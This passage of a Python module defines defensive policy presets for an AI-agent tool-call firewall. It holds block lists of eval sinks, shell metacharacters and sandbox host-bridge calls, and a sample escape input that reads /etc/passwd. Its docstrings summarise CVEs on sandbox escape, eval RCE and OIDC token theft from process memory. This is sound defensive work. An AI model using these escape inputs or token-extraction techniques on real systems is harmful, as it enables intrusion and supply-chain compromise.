        cfg["check"]("transfer", allow_high_value=False)   # raises
        cfg["check"]("transfer", allow_high_value=True)    # passes
        cfg["check"]("read_balance", allow_high_value=False)  # passes

    Primary sources:
      - https://www.bloomberg.com/news/articles/2026-04-19/crypto-hack-worth-290-million-triggers-defi-contagion-shock
      - https://thedefiant.io/news/defi/aave-price-crash-kelpdao-exploit-whale-dump-rxi8o9
    """
    pattern = re.compile(r"(?i)(transfer|bridge|approve|withdraw|borrow|liquidate|swap|mint|burn)")

    def is_high_value(tool_name: str) -> bool:
        return bool(pattern.search(tool_name or ""))

    def check(tool_name: str, allow_high_value: bool = False) -> None:
        if is_high_value(tool_name) and not allow_high_value:
            raise HighValueActionBlocked(
                f"tool {tool_name!r} matches the high-value pattern "
                f"({pattern.pattern!r}) and requires allow_high_value=True. "
                "Motivating incident: Kelp DAO LayerZero exploit 2026-04-19."
            )

    data: dict[str, Any] = {
        "check": check,
        "is_high_value": is_high_value,
        "pattern": pattern.pattern,
        "source": (
            "https://www.bloomberg.com/news/articles/2026-04-19/crypto-hack-worth-290-million-triggers-defi-contagion-shock"
        ),
    }
    _PID = "high_value_action_deny_by_default"
    return PresetBundle(
        data,
        preset_id=_PID,
        guards=_bind(
            _PID, CheckAdapter(data["check"], (HighValueActionBlocked,), _PID, passes="tool")
        ),
    )


class HighValueActionBlocked(AirlockError):
    """Raised when a high-value action runs without explicit opt-in."""


@preset(
    surface="manifest", use_instead="call bundle['check'](tools) before the tools are registered"
)
def flowise_cve_2025_59528_defaults() -> dict[str, Any]:
    """Preset-style factory returning the Flowise-eval checker.

    Usage::

        from agent_airlock.policy_presets import flowise_cve_2025_59528_defaults

        cfg = flowise_cve_2025_59528_defaults()
        cfg["check"](my_tool_manifests)

    Primary source:
      https://labs.cloudsecurityalliance.org/research/csa-research-note-flowise-mcp-rce-exploitation-20260409-csa/
    """
    return {
        "check": flowise_cve_2025_59528_check,
        "banned_tokens": _EVAL_TOKENS,
        "source": (
            "https://labs.cloudsecurityalliance.org/research/csa-research-note-flowise-mcp-rce-exploitation-20260409-csa/"
        ),
    }


@preset(
    surface="config",
    use_instead="run InspectorExposureGuard.scan_listeners() over bundle['inspector_ports'] at startup",
)
def mcp_inspector_exposure_guard_defaults(
    *,
    inspector_ports: frozenset[int] | None = None,
) -> dict[str, Any]:
    """Recommended config for the MCP Inspector exposure guard (v0.8.0+).

    CVE-2026-23744: MCPJam Inspector ≤ 1.4.2 binds to 0.0.0.0 by
    default with no auth, enabling remote install + execution of
    malicious MCP servers. This preset wires
    :class:`agent_airlock.mcp_spec.inspector_exposure_guard.InspectorExposureGuard`
    with the curated inspector port range (6274-6277). Complementary
    to v0.5.x ``bind_address_guard.py`` — that guard fires at config
    time, this one runs a runtime listener-scan on ``/proc/net/tcp``.

    Primary source:
      https://github.com/boroeurnprach/CVE-2026-23744-PoC
    """
    from .mcp_spec.inspector_exposure_guard import DEFAULT_INSPECTOR_PORTS

    return {
        "preset_id": "mcp_inspector_exposure_guard_2026_23744",
        "severity": "high",
        "default_action": "deny",
        "advisory_url": "https://github.com/boroeurnprach/CVE-2026-23744-PoC",
        "cves": ("CVE-2026-23744",),
        "inspector_ports": (
            inspector_ports if inspector_ports is not None else DEFAULT_INSPECTOR_PORTS
        ),
    }


@preset(surface="call", attaches=True)
def stdio_guard_eval_defaults_2026_05_15(
    *,
    extra_sinks: frozenset[str] = frozenset(),
    extra_vulnerable_packages: tuple[tuple[str, str], ...] = (),
) -> PresetBundle:
    """Recommended config for the bare-eval RCE guard (CVE-2026-44717 anchor, v0.8.0+).

    NVD 2026-05-15: MCP Calculate Server < 0.1.1 uses ``eval()`` to
    evaluate mathematical expressions without input sanitization,
    leading to RCE. Patched in 0.1.1 by pinning ``local_dict``.

    Complementary to v0.7.5 ``semantic_kernel_filter_eval_rce_2026_25592_26030_defaults``:
    that preset targets ``lambda`` / ``Expression.Lambda<>`` syntax;
    this one targets bare ``eval(`` / ``parse_expr(`` calls.

    Primary source:
      https://nvd.nist.gov/vuln/detail/CVE-2026-44717
    """
    from .mcp_spec.eval_rce_guard import DEFAULT_EVAL_SINKS, DEFAULT_VULNERABLE_PACKAGES

    data: dict[str, Any] = {
        "preset_id": "stdio_guard_eval_defaults_2026_05_15",
        "severity": "critical",
        "default_action": "deny",
        "advisory_url": "https://nvd.nist.gov/vuln/detail/CVE-2026-44717",
        "cves": ("CVE-2026-44717",),
        "sinks": DEFAULT_EVAL_SINKS | extra_sinks,
        "extra_sinks": extra_sinks,
        "vulnerable_packages": DEFAULT_VULNERABLE_PACKAGES + extra_vulnerable_packages,
    }
    from .mcp_spec.eval_rce_guard import EvalRCEGuard

    _PID = "stdio_guard_eval_defaults_2026_05_15"
    return PresetBundle(
        data,
        preset_id=_PID,
        guards=_bind(
            _PID,
            EvalRCEGuard(
                extra_sinks=extra_sinks, extra_vulnerable_packages=extra_vulnerable_packages
            ),
        ),
    )


# Default tool-name patterns for the MCP Calculate-Server class. Operators
# extend via ``extra_tool_name_patterns`` on the factory below.
_CALC_SERVER_TOOL_NAME_PATTERNS: tuple[str, ...] = (
    "calc",
    "calculate",
    "evaluate",
    "math_eval",
    "sympy_eval",
)


@preset(surface="call", attaches=True)
def mcp_calc_server_bundle_defaults_2026_05_15(
    *,
    extra_sinks: frozenset[str] = frozenset(),
    extra_metachars: frozenset[str] = frozenset(),
    extra_tool_name_patterns: tuple[str, ...] = (),
) -> PresetBundle:
    """Composition preset for the MCP Calculate-Server class (CVE-2026-44717 anchor, v0.8.1+).

    Honest framing: this preset does **not** introduce a new runtime
    detector. It composes two existing guards under a single
    ``preset_id`` namespace so security teams cataloguing
    CVE-2026-44717 coverage have one row to point to:

    - v0.8.0 :class:`agent_airlock.mcp_spec.eval_rce_guard.EvalRCEGuard`
      via :func:`stdio_guard_eval_defaults_2026_05_15` — catches the
      bare-eval / parse_expr sinks.
    - v0.7.6 :class:`agent_airlock.mcp_spec.stdio_command_injection_guard.StdioCommandInjectionGuard`
      via :func:`mcp_stdio_command_injection_preset_defaults` —
      catches shell metachars in argv vectors that often arrive at
      ``calculate``-shaped tools that shell out for ``bc`` /
      ``python -c``.

    The bundle is scoped to a curated tool-name pattern set
    (``calc``, ``calculate``, ``evaluate``, ``sympy_eval``,
    ``math_eval``) — at the policy layer this scoping is how the
    two underlying guards are applied selectively to calc-server
    class tools.

    Operators wanting bare-eval detection on every tool regardless
    of name should keep using :func:`stdio_guard_eval_defaults_2026_05_15`
    directly. This preset is the per-tool-class projection of that
    surface.

    Args:
        extra_sinks: Additional eval-sink labels on top of
            :data:`agent_airlock.mcp_spec.eval_rce_guard.DEFAULT_EVAL_SINKS`.
        extra_metachars: Additional shell metachars on top of the
            v0.7.6 default block-list.
        extra_tool_name_patterns: Additional tool-name patterns on
            top of the curated calc-server class set.

    Raises:
        TypeError: if any of the override args is not the documented
            collection type.

    Primary source:
      https://nvd.nist.gov/vuln/detail/CVE-2026-44717
    """
    from .mcp_spec.eval_rce_guard import DEFAULT_EVAL_SINKS, DEFAULT_VULNERABLE_PACKAGES

    if not isinstance(extra_sinks, frozenset):
        raise TypeError(f"extra_sinks must be a frozenset[str]; got {type(extra_sinks).__name__}")
    if not isinstance(extra_metachars, frozenset):
        raise TypeError(
            f"extra_metachars must be a frozenset[str]; got {type(extra_metachars).__name__}"
        )
    if not isinstance(extra_tool_name_patterns, tuple):
        raise TypeError(
            "extra_tool_name_patterns must be a tuple of str; got "
            f"{type(extra_tool_name_patterns).__name__}"
        )

    data: dict[str, Any] = {
        "preset_id": "mcp_calc_server_bundle_2026_05_15",
        "severity": "critical",
        "default_action": "deny",
        "advisory_url": "https://nvd.nist.gov/vuln/detail/CVE-2026-44717",
        "cves": ("CVE-2026-44717",),
        "tool_name_patterns": _CALC_SERVER_TOOL_NAME_PATTERNS + extra_tool_name_patterns,
        "eval_sinks": DEFAULT_EVAL_SINKS | extra_sinks,
        "vulnerable_packages": DEFAULT_VULNERABLE_PACKAGES,
        "extra_metachars": extra_metachars,
        "composes": (
            "stdio_guard_eval_defaults_2026_05_15",
            "mcp_stdio_command_injection_preset_defaults",
        ),
    }
    from .mcp_spec.eval_rce_guard import EvalRCEGuard
    from .mcp_spec.stdio_command_injection_guard import StdioCommandInjectionGuard

    _PID = "mcp_calc_server_bundle_2026_05_15"
    return PresetBundle(
        data,
        preset_id=_PID,
        guards=_bind(
            _PID,
            EvalRCEGuard(extra_sinks=extra_sinks),
            StdioCommandInjectionGuard(extra_metachars=extra_metachars),
            names=("eval", "stdio"),
        ),
    )


# Tool-name patterns for the code-execution tool class: a tool that forwards a
# model-written ``code`` argument into a runtime. Operators extend via
# ``extra_tool_name_patterns`` on the factory below.
_CODE_EXECUTION_TOOL_NAME_PATTERNS: tuple[str, ...] = (
    "generate_prefab_ui",
    "run_python",
    "execute_python",
    "execute_code",
    "code_interpreter",
    "run_code",
)


@preset(
    surface="call",
    attaches=True,
    use_instead="also set AirlockConfig(startup_hook_check='warn') (bundle['recommended_config'])",
)
def code_sandbox_bridge_defaults(
    *,
    extra_bridges: frozenset[str] = frozenset(),
    extra_tool_name_patterns: tuple[str, ...] = (),
) -> PresetBundle:
    """Refuse code-tool arguments that reach the sandbox host runtime (v0.10.31+).

    CVE-2026-120338 (CNA JFrog, NVD 2026-11-01, CVSS 3.1 10.0, CWE-94/269/693): a
    generative-UI tool ran caller-supplied Python inside a Pyodide-on-Deno
    sandbox whose host API was reachable from the sandboxed code and whose Deno
    process held read, write and network permission, so the code read and wrote
    files as the server user and persisted by writing a ``.pth`` into the server
    virtualenv. The remote path is an MCP tool (``generate_prefab_ui``) that
    forwards its ``code`` argument into the sandbox; on an unauthenticated
    server any client can call it.

    This preset turns on
    :class:`~agent_airlock.mcp_spec.code_sandbox_bridge_guard.CodeSandboxBridgeGuard`,
    scoped at the policy layer to the code-execution tool class
    (``generate_prefab_ui``, ``run_python``, ``execute_python``,
    ``execute_code``, ``code_interpreter``, ``run_code``). **Every bridge group
    denies** — the Pyodide-to-JS proxy (``from js import`` / ``import js`` /
    ``js.Deno`` / ``pyodide.ffi`` / ``pyodide.code`` and those modules imported by
    name), the ``Deno`` namespace used as anything but a read-only member (since
    0.19.1 every other member is refused, not a list of them), and the Node bridges
    (``child_process`` and the other host-reaching built-ins, ``process.binding``,
    ``process.dlopen``, the module loader by any other handle) — because legitimate code sent to a
    generative-UI tool is Python and Prefab components only: the sandbox ships
    the standard library plus the UI package and nothing reaches ``js``, so a
    ``js`` import in that argument is an escape, not a feature.

    Honest framing: this is a syntax-shape screen, the second defence at the
    argument seam. It does not catch a bridge assembled at run time inside the
    sandbox, and it is not a substitute for upgrading the sandbox runtime so the
    host API is unreachable and its permissions are revoked before untrusted
    code runs (how CVE-2026-120338 was fixed upstream). Recommended alongside:
    ``AirlockConfig(startup_hook_check="warn")`` on any process that hosts a
    code-execution tool (the default since V0.10.36; leave it on), so a persistence
    file written through another path is caught at the next process start, and the
    default :class:`SafePath` deny list, which refuses ``.pth`` writes into site
    directories.

    Args:
        extra_bridges: Additional host-bridge spellings to refuse, each matched
            as a literal substring.
        extra_tool_name_patterns: Additional tool-name patterns on top of the
            curated code-execution class set.

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` / ``advisory_url`` / ``cves`` keys, plus:

        - ``guard`` — the
          :class:`~agent_airlock.mcp_spec.code_sandbox_bridge_guard.CodeSandboxBridgeGuard`.
        - ``tool_name_patterns`` — the code-execution tool class this applies to.
        - ``owasp`` — ``"MCP05"``; ``cwe`` — ``("CWE-94", "CWE-269", "CWE-693")``.
        - ``recommended_config`` — ``{"startup_hook_check": "warn"}``.

    Raises:
        TypeError: ``extra_bridges`` is not a frozenset, or
            ``extra_tool_name_patterns`` is not a tuple.

    Usage::

        from agent_airlock.policy_presets import code_sandbox_bridge_defaults

        preset = code_sandbox_bridge_defaults()
        guard = preset["guard"]
        guard.evaluate({"code": "import js\\njs.Deno.readTextFile('/etc/passwd')"}).allowed
        # False

    Primary source:
      https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2026-120338
    """
    from .mcp_spec.code_sandbox_bridge_guard import CodeSandboxBridgeGuard

    if not isinstance(extra_bridges, frozenset):
        raise TypeError(
            f"extra_bridges must be a frozenset[str]; got {type(extra_bridges).__name__}"
        )
    if not isinstance(extra_tool_name_patterns, tuple):
        raise TypeError(
            "extra_tool_name_patterns must be a tuple of str; got "
            f"{type(extra_tool_name_patterns).__name__}"
        )

    guard = CodeSandboxBridgeGuard(extra_bridges=extra_bridges)
    data: dict[str, Any] = {
        "preset_id": "code_sandbox_bridge",
        "severity": "critical",
        "default_action": "deny",
        "advisory_url": "https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2026-120338",
        "cves": ("CVE-2026-120338",),
        "guard": guard,
        "tool_name_patterns": _CODE_EXECUTION_TOOL_NAME_PATTERNS + extra_tool_name_patterns,
        "owasp": "MCP05",
        "cwe": ("CWE-94", "CWE-269", "CWE-693"),
        "recommended_config": {"startup_hook_check": "warn"},
    }
    _PID = "code_sandbox_bridge"
    return PresetBundle(data, preset_id=_PID, guards=_bind(_PID, data["guard"]))


@preset(
    surface="config",
    use_instead="a CI regression budget for MetisInspiredCorpusBlockRateGuard; it checks no call",
)
def metis_inspired_corpus_block_rate_regression_defaults_2026_05_18(
    *,
    baseline_block_rate: float = 0.68,
    drift_threshold: float = 0.05,
) -> dict[str, Any]:
    """Recommended config for the v0.8.2 Metis-inspired corpus block-rate regression.

    Wires :class:`agent_airlock.regression_corpus.MetisInspiredCorpusBlockRateGuard`
    against agent-airlock's deterministic exploit-shape corpus
    (``tests/cves/corpora/metis_inspired_corpus_2026_05_18.json``).
    The gate fires when block rate drops below
    ``baseline_block_rate - drift_threshold``.

    Honest framing
    --------------
    This preset does NOT reproduce the Metis paper's POMDP attacker.
    Metis (arXiv:2605.10067, ICML 2026) is an adaptive attacker
    against a closed-loop LLM measuring response-level ASR.
    agent-airlock is a tool-call argument validator. The corpus
    here is fixed, derived from agent-airlock's own CVE fixtures,
    and measures **block rate** (inverse of ASR) on the guard chain
    — the Metis citation is motivational, not a claim of metric
    equivalence.

    Args:
        baseline_block_rate: Canonical first-run block rate locked
            into CI. Default 0.68 reflects the v0.8.2 corpus + the
            default (EvalRCEGuard + StdioCommandInjectionGuard) chain.
        drift_threshold: Allowed downward drift before the gate fires.
            Default 0.05 (5%).

    Raises:
        ValueError: ``baseline_block_rate`` outside ``[0.0, 1.0]`` or
            ``drift_threshold`` negative.

    Primary source:
      https://arxiv.org/abs/2605.10067
    """
    if not (0.0 <= baseline_block_rate <= 1.0):
        raise ValueError(f"baseline_block_rate must be in [0.0, 1.0]; got {baseline_block_rate!r}")
    if drift_threshold < 0.0:
        raise ValueError(f"drift_threshold must be non-negative; got {drift_threshold!r}")
    return {
        "preset_id": "metis_inspired_corpus_block_rate_regression_2026_05_18",
        "severity": "high",
        "default_action": "fail_release_gate",
        "advisory_url": "https://arxiv.org/abs/2605.10067",
        "anchor_paper": "Metis (arXiv:2605.10067, ICML 2026)",
        "fixture_path": "tests/cves/corpora/metis_inspired_corpus_2026_05_18.json",
        "guard_chain": "EvalRCEGuard + StdioCommandInjectionGuard",
        "baseline_block_rate": float(baseline_block_rate),
        "drift_threshold": float(drift_threshold),
        "honest_scope": (
            "Block-rate (inverse of ASR) regression on a deterministic "
            "exploit-shape corpus. NOT a reproduction of the Metis POMDP "
            "attacker — the paper is cited as motivation only."
        ),
    }


@preset(
    surface="transport",
    use_instead="match incoming requests against bundle['ua_patterns'] and bundle['body_markers']",
)
def stainless_provenance_probe_defaults(
    *,
    extra_ua_patterns: frozenset[str] = frozenset(),
    extra_body_markers: tuple[str, ...] = (),
) -> dict[str, Any]:
    """Recommended config for the v0.8.3 Stainless SDK-provenance probe.

    Wires :func:`agent_airlock.sdk_provenance.classify_sdk_lineage` to
    the default Stainless marker pattern sets. The preset is **visibility-
    only** — ``default_action`` is ``tag_only``. agent-airlock does NOT
    automatically intercept HTTP; operators call the classifier from
    their own audit hooks and attach the result onto trajectory events.

    Honest scope
    ------------
    This preset does NOT block, deny, or refuse anything. It is a
    classifier preset that returns marker pattern sets. agent-airlock's
    decorator wraps a Python tool function — it does not see outbound
    HTTP headers itself. The ``decorator-in-process`` model is a
    deliberate anti-pivot choice (in-process decorator, not a proxy/sidecar).

    Anchor
    ------
    Anthropic announced the acquisition of Stainless on 2026-05-13
    and the wind-down of hosted Stainless products. Operators wanting
    visibility into MCP servers generated by the deprecated Stainless
    toolchain can use this preset's pattern set.

    Args:
        extra_ua_patterns: Additional User-Agent header substrings
            (case-insensitive) to flag on top of
            :data:`agent_airlock.sdk_provenance.DEFAULT_STAINLESS_UA_PATTERNS`.
        extra_body_markers: Additional response-body banner substrings
            (case-insensitive) to flag on top of
            :data:`agent_airlock.sdk_provenance.DEFAULT_STAINLESS_BODY_MARKERS`.

    Raises:
        TypeError: ``extra_ua_patterns`` is not a frozenset, or
            ``extra_body_markers`` is not a tuple.

    Primary source:
      https://www.anthropic.com/news/anthropic-acquires-stainless
    """
    from .sdk_provenance import DEFAULT_STAINLESS_BODY_MARKERS, DEFAULT_STAINLESS_UA_PATTERNS

    if not isinstance(extra_ua_patterns, frozenset):
        raise TypeError(
            f"extra_ua_patterns must be a frozenset[str]; got {type(extra_ua_patterns).__name__}"
        )
    if not isinstance(extra_body_markers, tuple):
        raise TypeError(
            f"extra_body_markers must be a tuple of str; got {type(extra_body_markers).__name__}"
        )

    return {
        "preset_id": "stainless_provenance_probe_2026_05_19",
        "severity": "info",
        "default_action": "tag_only",
        "advisory_url": "https://www.anthropic.com/news/anthropic-acquires-stainless",
        "anchor_event": "Anthropic acquires Stainless (2026-05-13); hosted SDK generator winding down",
        "ua_patterns": DEFAULT_STAINLESS_UA_PATTERNS | extra_ua_patterns,
        "body_markers": DEFAULT_STAINLESS_BODY_MARKERS + extra_body_markers,
        "honest_scope": (
            "Visibility-only classifier preset. Returns marker pattern sets "
            "the operator passes to classify_sdk_lineage() from their own "
            "audit hooks. agent-airlock does NOT auto-intercept HTTP."
        ),
    }


@preset(
    surface="manifest",
    use_instead="build OpenAPIDriftGuard from bundle['spec'] and bundle['drift_mode'] and check the served OpenAPI document",
)
def openapi_doc_drift_guard_defaults(
    *,
    spec: Mapping[str, Any],
    drift_mode: str = "strict",
) -> dict[str, Any]:
    """Recommended config for the v0.8.1 OpenAPI Drift Guard.

    Wires :class:`agent_airlock.mcp_spec.openapi_drift_guard.OpenAPIDriftGuard`
    to the operator-supplied OpenAPI 3.x spec at the configured
    drift mode. The Hermes paper (arXiv:2605.14312) finding maps to
    a runtime body-shape gate one layer above the v0.7.x / v0.8.0
    exploit-shape guards.

    Args:
        spec: Parsed OpenAPI document as a dict. The caller is
            responsible for loading and parsing — agent-airlock does
            not import PyYAML or any spec-loader.
        drift_mode: ``"strict"`` (default) / ``"warn"`` / ``"shadow"``.

    Raises:
        TypeError: ``spec`` is not a mapping.
        ValueError: ``drift_mode`` is unknown.

    Primary source:
      https://arxiv.org/abs/2605.14312
    """
    if not isinstance(spec, Mapping):
        raise TypeError(f"spec must be a dict-like mapping; got {type(spec).__name__}")
    if drift_mode not in ("strict", "warn", "shadow"):
        raise ValueError(f"drift_mode must be 'strict'|'warn'|'shadow'; got {drift_mode!r}")
    return {
        "preset_id": "openapi_doc_drift_guard_2026_05_17",
        "severity": "medium",
        "default_action": "deny" if drift_mode == "strict" else "allow",
        "advisory_url": "https://arxiv.org/abs/2605.14312",
        "drift_mode": drift_mode,
        "spec": dict(spec),
    }


#: Hours a registry version must have been public before a guard built from
#: :func:`npm_oidc_publish_window_guard_defaults` admits it: seven days, as pnpm recommends
#: for ``minimumReleaseAge``. The preset's default since 0.10.37; ``min_release_age_hours=None``
#: turns the check off.
DEFAULT_MIN_RELEASE_AGE_HOURS = 168


#: Whether this process has logged that the preset built no OSV lookup (0.19.0): once.
_malware_lookup_off_warned = False


def _warn_malware_lookup_off(why: str) -> None:
    """Log, once per process, that ``malware_lookup="osv"`` built no lookup, and why."""
    global _malware_lookup_off_warned
    if _malware_lookup_off_warned:
        return
    _malware_lookup_off_warned = True
    logger.warning(
        "oidc_publish_window_malware_lookup_off",
        reason=why,
        hint=(
            "the OSV lookup is built only beside the registry lookup the preset builds; "
            "pass malware_lookup=osv_malware_lookup() to use it with your own, or "
            "malware_lookup='off' to say so"
        ),
    )


#: Whether this process has logged that the preset built no advisory lookup (0.19.3): once.
_advisory_lookup_off_warned = False


def _warn_advisory_lookup_off(why: str) -> None:
    """Log, once per process, that ``vulnerable_versions`` is on but no advisory lookup was
    built, so the preset returns it ``"off"``."""
    global _advisory_lookup_off_warned
    if _advisory_lookup_off_warned:
        return
    _advisory_lookup_off_warned = True
    logger.warning(
        "oidc_publish_window_advisory_lookup_off",
        reason=why,
        hint=(
            "the advisory lookup reads the answers of the OSV malware lookup the preset "
            "builds with malware_lookup='osv'; build the guard with "
            "advisory_lookup=osv_advisory_lookup() to use it with your own lookups, or pass "
            "vulnerable_versions='off' to say so"
        ),
    )


#: Whether this process has logged that the preset left the dependency check off (0.19.0).
_dependency_check_off_warned = False


def _warn_dependency_check_off(why: str) -> None:
    """Log, once per process, that the non-registry dependency check is off, and why."""
    global _dependency_check_off_warned
    if _dependency_check_off_warned:
        return
    _dependency_check_off_warned = True
    logger.warning(
        "oidc_publish_window_dependency_check_off",
        reason=why,
        hint=(
            "the dependencies are read from the npm packument that "
            "registry_release_time_lookup() fetches; pass one (or build the guard with "
            "refuse_non_registry_dependencies=True and a lookup whose release() returns them), "
            "or refuse_non_registry_dependencies=False to say so"
        ),
    )


def _frozen_hosts(hosts: object) -> frozenset[str]:
    """``allowed_source_hosts`` checked as the preset takes it: a frozenset of host names."""
    if not isinstance(hosts, frozenset):
        raise TypeError(
            f"allowed_source_hosts must be a frozenset[str]; got {type(hosts).__name__}"
        )
    from .mcp_spec.oidc_publish_window_guard import source_host_entry

    for host in hosts:
        source_host_entry(host)  # the guard's own check, so no preset carries a bad host
    return hosts


@preset(surface="call", attaches=True)
def npm_oidc_publish_window_guard_defaults(
    *,
    blast_list: frozenset[tuple[str, str, str]] | None = None,
    include_malware_feed: bool = True,
    installs_from: str | None = None,
    match_rescoped: bool = True,
    min_release_age_hours: int | None = DEFAULT_MIN_RELEASE_AGE_HOURS,
    release_time_lookup: ReleaseTimeLookup | None = None,
    unknown_release_age: Literal["allow", "deny"] = "deny",
    release_age_allow: frozenset[str] = frozenset(),
    malware_lookup: Literal["osv", "off"] | MalwareLookup = "osv",
    unknown_malware_status: Literal["allow", "deny"] = "allow",
    refuse_non_registry_sources: bool = True,
    refuse_non_registry_dependencies: bool = True,
    allowed_source_hosts: frozenset[str] = frozenset(),
    check_dependencies_for_malware: bool = True,
    vulnerable_versions: Literal["off", "warn", "deny"] = "warn",
    vulnerable_min_severity: Literal["LOW", "MODERATE", "HIGH", "CRITICAL"] = "HIGH",
    vulnerable_allow: frozenset[str] = frozenset(),
) -> PresetBundle:
    """Recommended config for the TanStack 2026-05-11 OIDC publish-window guard.

    The TanStack 2026-05-11 postmortem disclosed that an attacker
    extracted the runner's OIDC token directly from ``/proc/<pid>/maps``
    and ``/proc/<pid>/mem`` of the Runner.Worker process and used it
    to republish 42 packages × 84 versions outside the workflow's own
    publish step. Airlock's runtime surface for this class is "agent
    that fetches / runs just-mutated package versions should reject
    blast-list pairs". This preset wires
    :class:`agent_airlock.mcp_spec.oidc_publish_window_guard.OIDCPublishWindowGuard`
    with the incident's blast list: the 84 versions GHSA-g7cv-rxg3-hmpx
    (CVE-2026-45321) lists, 42 npm packages at two exact versions each. Until
    0.10.28 the shipped list was a placeholder snapshot whose versions no
    install could match.

    The list is a frozenset of ``(ecosystem, name, version)`` tuples.
    Operators on a non-default vocabulary can pass their own list.

    Since 0.10.32 it also carries the malware advisory snapshot
    (:func:`agent_airlock.mcp_spec.malware_advisory_feed.load_malware_blast_snapshot`): its
    exact releases are unioned into ``blast_list``, and the packages whose every version is
    malicious come back as ``blocked_packages``, with ``advisories`` naming the advisory for
    each. Since 0.10.36 ``rescoped_names``
    (:func:`agent_airlock.mcp_spec.malware_advisory_feed.rescoped_name_index`) indexes the
    snapshot's scoped MCP package names by basename, so a listed MCP server republished under
    another scope is refused before any advisory names it (GHSA-m5xq-h2p4-962g:
    ``@fdcasj_dfew/md-doc-mcp``, the ``@ifasn/md-doc-mcp`` family under a new scope). A
    legitimate package sharing a listed basename goes on the guard's ``rescope_allow``.

    A list names a package only after someone has reviewed it: GHSA-h82f-cjm4-g22r
    (``@guicai777/mcp-doctor`` 1.0.1) was installable for four days before its advisory, and
    the five malware advisories of 2026-11-25 (GHSA-jxr7-4663-2qrm, GHSA-7vxr-6h54-ww37,
    GHSA-5gwx-j786-m4mq, GHSA-3fgm-7pvj-pj4r, GHSA-4c46-v99r-6h9r) named releases no
    snapshot listed. So the preset refuses a version published less than
    ``min_release_age_hours`` before the call, as pnpm's ``minimumReleaseAge`` does: on by
    default since 0.10.37, at :data:`DEFAULT_MIN_RELEASE_AGE_HOURS` (168, seven days); it was
    opt-in in 0.10.36. The publish time comes from
    :func:`agent_airlock.mcp_spec.release_age.registry_release_time_lookup` unless you pass
    your own ``release_time_lookup``: an HTTPS request to registry.npmjs.org or pypi.org for
    each name and version the guard has not seen (it keeps exact-version answers; a spec with
    no exact version is asked each time). A version whose age cannot be read is refused
    (``unknown_release_age="deny"``), so an offline or air-gapped host passes a
    ``release_time_lookup`` of its own (a mirror's publish times), lists the names it trusts
    in ``release_age_allow``, or passes ``min_release_age_hours=None`` to turn the check off.
    :class:`~agent_airlock.mcp_spec.oidc_publish_window_guard.OIDCPublishWindowGuard` built
    by hand keeps its own default, no release-age check, and logs a warning saying so.

    The snapshot also ends at its date: MAL-2026-21078 (``gate-local-mcp`` 1.19.2) was
    published on 2026-12-03, after the 2026-11-20 snapshot, and the version was already older
    than seven days. So since 0.19.0, whenever the preset builds the registry lookup it also
    builds :func:`agent_airlock.mcp_spec.malware_lookup.osv_malware_lookup`, and the guard asks
    OSV about the exact version each spec resolves to (one more HTTPS request per version, to
    api.osv.dev, kept for an hour). ``malware_lookup="off"`` turns it off; a callable replaces
    it. A version OSV cannot answer for is admitted with a note naming the snapshot's date
    (``unknown_malware_status="allow"``), or refused under ``"deny"``. A caller that passes its
    own ``release_time_lookup`` (a mirror) gets no OSV lookup unless it passes one too. Build
    the guard from all of them.

    The same OSV answer lists the version's other advisories, which the malware lookup drops:
    ``@circleci/mcp-server-circleci`` 0.19.1 has GHSA-xv5j-cwgj-22r4 (CVE-2026-95858,
    CRITICAL), fixed in 0.19.2, and was admitted with no note. So since 0.19.3 the preset
    also builds :func:`agent_airlock.mcp_spec.malware_lookup.osv_advisory_lookup` on the
    malware lookup's answers (no second request), and the guard notes each advisory at or
    above ``vulnerable_min_severity`` (``vulnerable_versions="warn"``, the default), or
    refuses the version under ``"deny"``. An advisory with no severity, or an answer OSV
    could not give, is noted and never refuses. The advisory lookup is built only beside the
    ``"osv"`` malware lookup; with ``malware_lookup="off"`` or a callable there is none, and
    ``vulnerable_versions`` comes back ``"off"`` (logged once as
    ``oidc_publish_window_advisory_lookup_off`` unless the malware lookup was turned off).

    Since 0.19.0 the preset also refuses what installs from outside a registry, which no
    list, release age or malware lookup can judge: a spec or ``version`` that is a URL off the
    npm registry, a git spec (``git+``, ``git://``, ``github:``, ``gitlab:``, ``bitbucket:``,
    the ``user/repo`` shorthand) or a PEP 508 direct reference
    (``refuse_non_registry_sources``, MAL-2026-21564's ``https://.../uttr.tar``), and an npm
    version whose manifest names such a dependency (``refuse_non_registry_dependencies``,
    MAL-2026-21623, MAL-2026-21564, MAL-2026-21130). The dependencies are read from the
    packument the release-age lookup already fetched, one hop deep, so they cost no request
    of their own; a manifest that cannot be read follows ``unknown_release_age``. A local
    path (``./``, ``../``, ``~``, ``file:``) is not refused. ``allowed_source_hosts`` names
    the hosts a source or dependency may come from (your own git server). The dependency
    check needs the registry lookup's answers: with your own ``release_time_lookup`` it is
    on only when that is a :class:`~agent_airlock.mcp_spec.release_age.RegistryLookup`, and
    otherwise logs ``oidc_publish_window_dependency_check_off`` once per process::

        cfg = npm_oidc_publish_window_guard_defaults(
            installs_from="npm",
            release_age_allow=frozenset({"@yourco/internal-tool"}),  # yours, published today
        )
        guard = OIDCPublishWindowGuard(
            blast_list=cfg["blast_list"],
            blocked_packages=cfg["blocked_packages"],
            advisories=cfg["advisories"],
            installs_from=cfg["installs_from"],
            rescoped_names=cfg["rescoped_names"],
            min_release_age=cfg["min_release_age"],
            release_time_lookup=cfg["release_time_lookup"],
            unknown_release_age=cfg["unknown_release_age"],
            release_age_allow=cfg["release_age_allow"],
            malware_lookup=cfg["malware_lookup"],
            unknown_malware_status=cfg["unknown_malware_status"],
            malware_snapshot_as_of=cfg["malware_snapshot_as_of"],
            refuse_non_registry_sources=cfg["refuse_non_registry_sources"],
            refuse_non_registry_dependencies=cfg["refuse_non_registry_dependencies"],
            allowed_source_hosts=cfg["allowed_source_hosts"],
            check_dependencies_for_malware=cfg["check_dependencies_for_malware"],
            advisory_lookup=cfg["advisory_lookup"],
            vulnerable_versions=cfg["vulnerable_versions"],
            vulnerable_min_severity=cfg["vulnerable_min_severity"],
            vulnerable_allow=cfg["vulnerable_allow"],
            rescope_allow=frozenset({"@yourco/md-doc-mcp"}),  # only if you publish one
        )

    Args:
        blast_list: Replaces the pairs (the incident list and the snapshot's). The
            snapshot's whole packages still come back unless ``include_malware_feed`` is off.
        include_malware_feed: False leaves the snapshot out: the incident list only, no
            ``blocked_packages``.
